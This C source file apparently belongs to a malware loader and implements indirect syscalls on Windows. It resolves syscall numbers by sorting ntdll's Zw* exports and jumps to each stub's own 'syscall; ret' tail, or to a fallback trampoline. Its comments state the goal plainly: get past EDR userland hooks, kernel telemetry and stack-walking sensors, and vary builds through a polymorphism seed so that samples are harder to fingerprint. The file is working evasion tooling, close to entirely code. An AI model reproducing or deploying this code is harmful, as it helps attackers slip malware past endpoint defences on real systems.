#include "Syscalls.h"
#include "ApiHashing.h"
#include "Common.h"

#define MAX_SYSCALLS 1024

/* How far into a Zw* stub to look for its own `syscall; ret` tail.  Current
 * Windows stubs are `mov r10,rcx; mov eax,SSN; test [7FFE0308h],1; ...` —
 * the tail always lands well within 32 bytes. */
#define SYSCALL_TAIL_SCAN 32

typedef struct _SYSCALL_ENTRY {
    DWORD Hash;
    DWORD RVA;
    DWORD SSN;
    PVOID SyscallAddr; /* this stub's own `syscall; ret`, NULL when hooked */
    DWORD Order;       /* export-table insertion order; stable tie-breaker */
} SYSCALL_ENTRY, *PSYSCALL_ENTRY;

// Global array to hold parsed syscalls
static SYSCALL_ENTRY g_Syscalls[MAX_SYSCALLS];
static DWORD g_SyscallCount = 0;
static PVOID g_CleanTrampoline = NULL;

/* ntdll Zw* exports come out of the export table nearly in RVA order, so
 * insertion sort is effectively O(n) almost every time. Half of the loader
 * variants use selection sort instead: same result, different code shape. */
static void SortSyscalls() {
#if (POLY_SEED & 2)
    for (DWORD i = 0; i < g_SyscallCount; i++) {
        DWORD min = i;
        for (DWORD j = i + 1; j < g_SyscallCount; j++) {
            if (g_Syscalls[j].RVA < g_Syscalls[min].RVA ||
                (g_Syscalls[j].RVA == g_Syscalls[min].RVA &&
                 g_Syscalls[j].Order < g_Syscalls[min].Order))
                min = j;
        }
        if (min != i) {
            SYSCALL_ENTRY tmp = g_Syscalls[i];
            g_Syscalls[i] = g_Syscalls[min];
            g_Syscalls[min] = tmp;
        }
    }
#else
    for (DWORD i = 1; i < g_SyscallCount; i++) {
        SYSCALL_ENTRY key = g_Syscalls[i];
        int j = (int)i - 1;
        while (j >= 0 && (g_Syscalls[j].RVA > key.RVA ||
                          (g_Syscalls[j].RVA == key.RVA &&
                           g_Syscalls[j].Order > key.Order))) {
            g_Syscalls[j + 1] = g_Syscalls[j];
            j--;
        }
        g_Syscalls[j + 1] = key;
    }
#endif
    for (DWORD i = 0; i < g_SyscallCount; i++) {
        g_Syscalls[i].SSN = i;
    }
}

/* Locate the `syscall; ret` (0F 05 C3) tail of a single Zw* stub.
 *
 * Why per-stub instead of one shared gadget: kernel-side telemetry can pair
 * the SSN in EAX with the RIP of the `syscall` instruction, and it can resolve
 * that RIP back to an owning function.  Jumping everything to one site means
 * every call reports a syscall instruction inside a function whose SSN it does
 * not own — a permanent, systematic mismatch — plus a single address that is
 * identical across every build (trivial cross-sample fingerprint).
 * Returning into the stub the SSN actually belongs to keeps the SSN↔RIP↔owner
 * chain coherent, and the site rotates naturally per syscall.
 *
 * The tail is never patched by EDR userland hooks (those rewrite the stub's
 * entry bytes), so it is the same code a clean ntdll mapping would have, in
 * MEM_IMAGE memory backed by ntdll.dll on disk.  The stub's own RUNTIME_FUNCTION
 * covers this address, so stack walkers unwind cleanly.
 *
 * Caller has already rejected forwarders (their RVA points at a string in the
 * export directory, not at code). */
static PVOID FindStubSyscallSite(PBYTE pBase, DWORD imageSize, DWORD rva) {
    if (rva == 0 || rva >= imageSize) return NULL;

    DWORD avail = imageSize - rva;
    if (avail > SYSCALL_TAIL_SCAN) avail = SYSCALL_TAIL_SCAN;
    if (avail < 3) return NULL;

    PBYTE pStub = pBase + rva;
    for (DWORD i = 0; i + 2 < avail; i++) {
        if (pStub[i] == 0x0F && pStub[i + 1] == 0x05 && pStub[i + 2] == 0xC3)
            return (PVOID)(pStub + i);
    }

    /* Hooked or otherwise re-encoded stub — caller falls back to the global
     * clean trampoline. */
    return NULL;
}

// Parse a given ntdll image and extract RVAs of all Zw/Nt* functions
static BOOL ParseNtdllSyscalls(PBYTE pBase) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;

    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return FALSE;

    IMAGE_DATA_DIRECTORY exportDir = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (exportDir.Size == 0 || exportDir.VirtualAddress == 0) return FALSE;

    PIMAGE_EXPORT_DIRECTORY pExport = (PIMAGE_EXPORT_DIRECTORY)(pBase + exportDir.VirtualAddress);

    PDWORD pAddrOfFunctions = (PDWORD)(pBase + pExport->AddressOfFunctions);
    PDWORD pAddrOfNames = (PDWORD)(pBase + pExport->AddressOfNames);
    PWORD pAddrOfOrdinals = (PWORD)(pBase + pExport->AddressOfNameOrdinals);
    DWORD imageSize = pNt->OptionalHeader.SizeOfImage;

    g_SyscallCount = 0;

    for (DWORD i = 0; i < pExport->NumberOfNames; i++) {
        char* pFuncName = (char*)(pBase + pAddrOfNames[i]);

        // Only interested in Zw*(Nt) functions
        if (pFuncName[0] == 'Z' && pFuncName[1] == 'w') {
            /* SSN is the post-sort index, so dropping an entry shifts every
             * later SSN by one — silently truncating hands out wrong syscall
             * numbers. Overflow must be a hard failure with no table left. */
            if (g_SyscallCount >= MAX_SYSCALLS) {
                g_SyscallCount = 0;
                return FALSE;
            }

            DWORD rva = pAddrOfFunctions[pAddrOfOrdinals[i]];

            g_Syscalls[g_SyscallCount].Hash = Djb2HashA(pFuncName);
            g_Syscalls[g_SyscallCount].RVA = rva;
            g_Syscalls[g_SyscallCount].SSN = 0; // Will be assigned later
            g_Syscalls[g_SyscallCount].Order = g_SyscallCount;

            /* A forwarder's RVA points inside the export directory (at a
             * "MODULE.Func" string), never at code — nothing to scan there.
             * Zw* exports are not forwarded on Windows, this is pure defence. */
            g_Syscalls[g_SyscallCount].SyscallAddr = NULL;
            if (rva < exportDir.VirtualAddress ||
                rva >= exportDir.VirtualAddress + exportDir.Size)
                g_Syscalls[g_SyscallCount].SyscallAddr = FindStubSyscallSite(pBase, imageSize, rva);

            g_SyscallCount++;
        }
    }
    return TRUE;
}

/* Scans .text for the FIRST `syscall; ret` (0F 05 C3).
 *
 * This is now only the fallback trampoline: every Zw* stub that still carries
 * its own tail gets a dedicated site via FindStubSyscallSite.  A stub that was
 * hooked or re-encoded loses its tail, and those calls land here instead.
 * The shared site is not inside any Zw* stub, so SSN and syscall RIP disagree
 * for calls routed through it — acceptable for the rare hooked stub, not as
 * the default path.
 *
 * The 3-byte sequence is the standard tail of every Nt* stub.  EDR userland
 * inline hooks target the *entry point* of exported Nt* functions (first
 * 5-15 bytes), never the syscall instruction at the end — hooking the middle
 * of a stub would break its semantics.  The bytes at any matching site
 * inside process ntdll's .text are therefore unmodified, identical to what
 * a clean \KnownDlls\ntdll.dll mapping would yield, and (crucially) live in
 * MEM_IMAGE memory backed by ntdll.dll on disk.
 *
 * That last property is the OPSEC win: when an ETW kernel callstack walker
 * (or any RtlVirtualUnwind-based EDR sensor) starts from the syscall RIP it
 * lands inside an image-backed module rather than MEM_PRIVATE — no
 * "unbacked syscall" IOC.  An earlier revision copied the 3 bytes to a
 * private RX buffer to avoid leaving a secondary ntdll mapping in the
 * process; that traded a low-signal IOC for a much higher-signal one. */
static PVOID FindCleanTrampoline(PBYTE pBase) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);

    /* need RUNTIME_FUNCTION coverage — FindJmpRbxGadget already does this,
     * trampoline should too so EDR stack walkers don't flag the site */
    IMAGE_DATA_DIRECTORY pdataDir = pNt->OptionalHeader.DataDirectory[3]; /* IMAGE_DIRECTORY_ENTRY_EXCEPTION */
    PRUNTIME_FUNCTION pRF = NULL;
    DWORD rfCount = 0;
    if (pdataDir.VirtualAddress && pdataDir.Size) {
        pRF = (PRUNTIME_FUNCTION)(pBase + pdataDir.VirtualAddress);
        rfCount = pdataDir.Size / sizeof(RUNTIME_FUNCTION);
    }

    PIMAGE_SECTION_HEADER pSection = IMAGE_FIRST_SECTION(pNt);
    for (int i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (custom_strcmp((char*)pSection[i].Name, ".text") == 0) {
            PBYTE pText = pBase + pSection[i].VirtualAddress;
            DWORD dwSize = pSection[i].Misc.VirtualSize;

            for (DWORD j = 0; j + 2 < dwSize; j++) {
                if (pText[j] == 0x0F && pText[j + 1] == 0x05 && pText[j + 2] == 0xC3) {
                    if (!pRF || rfCount == 0) return (PVOID)(pText + j);

                    DWORD rva = (DWORD)((pText + j) - pBase);
                    for (DWORD k = 0; k < rfCount; k++) {
                        if (rva >= pRF[k].BeginAddress && rva < pRF[k].EndAddress) {
                            if (!(pRF[k].UnwindData & 1))
                                return (PVOID)(pText + j);
                            break;
                        }
                    }
                    /* Not inside a valid RUNTIME_FUNCTION — keep scanning */
                }
            }
        }
    }
    return NULL;
}

BOOL Syscalls_Init(void) {
    HMODULE hNtdll = GetModuleHandleH(g_Hash_ntdll);
    if (!hNtdll) return FALSE;

    /* 1. Parse process ntdll exports — SYSCALL_ENTRY[hash, RVA] table. */
    if (!ParseNtdllSyscalls((PBYTE)hNtdll)) return FALSE;

    /* 2. Sort by RVA, assign sequential SSNs (FreshyCalls technique).
     *    Works on hooked ntdll because EDR hooks don't reorder exports. */
    SortSyscalls();

    /* 3. Locate a fallback `syscall; ret` in process ntdll's .text — see the
     *    header note on FindCleanTrampoline.  Per-stub sites were already
     *    recorded by step 1; this one covers stubs whose tail is gone. */
    g_CleanTrampoline = FindCleanTrampoline((PBYTE)hNtdll);
    if (!g_CleanTrampoline) return FALSE;

    return TRUE;
}

BOOL Syscalls_GetParamsByHash(DWORD dwApiHash, PDWORD pdwSsn, PVOID* ppTrampoline) {
    if (!pdwSsn || !ppTrampoline || !g_CleanTrampoline) return FALSE;

    // Use the Zw* equivalent hash for Nt* functions.
    // Usually Nt and Zw resolve to the same SSN and logic, but this array is built using Zw names.
    // In this StubNtApi mappings, if we use HASH_Nt*, we should search for HASH_Zw*
    // A simple trick: if we didn't find the hash, we can search by replacing 'N'/'t' with 'Z'/'w' before hashing.
    // But since ApiHashing hashes the exact string, the caller must pass the HASH of the Zw function or we check both.
    for (DWORD i = 0; i < g_SyscallCount; i++) {
        if (g_Syscalls[i].Hash == dwApiHash) {
            *pdwSsn = g_Syscalls[i].SSN;
            /* Per-stub site wins: it keeps SSN, syscall RIP and owning function
             * consistent for kernel-side correlation.  Fallback only when the
             * stub had no intact `syscall; ret` inside the scan window. */
            *ppTrampoline = g_Syscalls[i].SyscallAddr ? g_Syscalls[i].SyscallAddr : g_CleanTrampoline;
            return TRUE;
        }
    }
    return FALSE;
}
